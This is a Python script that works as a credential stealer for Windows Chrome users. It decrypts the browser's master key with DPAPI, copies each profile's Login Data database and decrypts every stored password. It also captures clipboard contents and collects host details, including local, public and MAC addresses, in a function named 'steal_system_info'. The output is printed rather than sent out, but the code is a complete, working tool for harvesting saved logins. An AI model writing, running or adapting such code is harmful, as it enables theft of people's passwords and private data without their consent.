import os
import json
import base64
from win32crypt import CryptUnprotectData
import shutil
import sqlite3
from Crypto.Cipher import AES
import pyperclip 
import platform 
import socket
import re
import uuid
import requests

def get_decryption_key():
    try:
        local_state_path = os.path.join(os.environ.get('USERPROFILE', ''), 'AppData', 'Local', 'Google', 'Chrome', 'User Data', 'Local State')
        with open(local_state_path, 'r', encoding='utf-8') as file:
            local_state = json.loads(file.read())
        encrypted_key = base64.b64decode(local_state['os_crypt']['encrypted_key'])
        encrypted_key = encrypted_key[5:]
        return CryptUnprotectData(encrypted_key, None, None, None, 0)[1]
    except Exception as e:
        print(f"Error while obtaining decryption key: {e}")
        return None
            
def decrypt_password(password, key):
    if not key:
        return None
    try:
        if not password:
            return None
        password = bytes(password)
        if password[:3] in (b'v10', b'v11'):
            iv = password[3:15]
            encrypted_password = password[15:-16]
            tag = password[-16:]
            cipher = AES.new(key, AES.MODE_GCM, nonce=iv)
            decrypted_pass = cipher.decrypt_and_verify(encrypted_password, tag)
            return decrypted_pass.decode()
        elif password[:3] == b'v20':
            # v20 uses App-Bound Encryption — cannot decrypt offline
            return None
        else:
            return CryptUnprotectData(password, None, None, None, 0)[1].decode()
    except Exception as e:
        print(f'Error Decrypting Password :{e}')
        return None
    

def extract_browser_password():
    key = get_decryption_key()
    if key is None:
        return []
    credentials = []
    profiles = []
    base_path = os.path.join(os.environ.get('USERPROFILE', ''), r'AppData/Local/Google/Chrome/User Data')
    for folder in os.listdir(base_path):
        folder_path = os.path.join(base_path, folder)
        if not os.path.isdir(folder_path):
            continue
        if folder == "Default" or folder.startswith("Profile "):
            profiles.append(folder) 
    for profile in profiles:
        login_db_path = os.path.join(base_path, profile, 'Login Data')
        if os.path.exists(login_db_path):
            conn = None
            cursor = None
            try:
                shutil.copy2(login_db_path, 'Login Data.db')
                conn = sqlite3.connect('Login Data.db')
                cursor = conn.cursor()
                cursor.execute('SELECT origin_url, username_value, password_value FROM logins')
                for row in cursor.fetchall():
                    origin_url = row[0]
                    username = row[1]
                    encrypted_password = row[2]
                    decrypted_password = decrypt_password(encrypted_password, key)
                    if decrypted_password:
                        credentials.append({
                            'profile' : profile,
                            'url' : origin_url,
                            'username' : username, 
                            'password' : decrypted_password
                        })
            except Exception as e:
                print(f"Error extracting data from {profile} : {e}")
            finally:
                if cursor:
                    cursor.close()
                if conn:
                    conn.close()
                if os.path.exists('Login Data'):
                    os.remove('Login Data')
                if os.path.exists('Login Data.db'):
                    os.remove('Login Data.db')
    return credentials

def capture_clipboard():
    try:
        clipboard_content = pyperclip.paste()
        return clipboard_content
    except Exception as e:
        print(f"Error capturing clipboard content : {e}")
        return None

def steal_system_info():
    try:
        info = {
            'platform': platform.system(),
            'platform-release': platform.release(),
            'platform-version': platform.version(),
            'architecture': platform.machine(),
            'hostname': socket.gethostname(),
            'ip-address': socket.gethostbyname(socket.gethostname()),
            'mac-address': ':'.join(re.findall('..', '%012x' % uuid.getnode())),
            'processor': platform.processor(),
        }
        try:
            response = requests.get('https://api.ipify.org?format=json', timeout=5)
            global_ip = response.json().get('ip', 'N/A')
            info['global-ip-address'] = global_ip
        except Exception as e:
            print(f'Error fetching global IP address. : {e}')
            info['global-ip-address'] = 'Could not fetch global IP address'
        return info
    except Exception as e:
        print(f"Error capturing system info. : {e}")
        return {}

    
if __name__ == '__main__':
    
    passwords = extract_browser_password()
    print("Extracted Browser Passwords")
    for cred in passwords:
        print(f"Profile: {cred['profile']}")
        print(f"URL: {cred['url']}")
        print(f"Username: {cred['username']}")
        print(f"Password: {cred['password']}")
        print('-' * 40)

    clipboard_content = capture_clipboard()
    if clipboard_content:   
        print('\nClipboard Content:')
        print(clipboard_content)

    system_info = steal_system_info()
    print('\nSystem Information:')
    for key, value in system_info.items():
        print(f'{key}:{value}')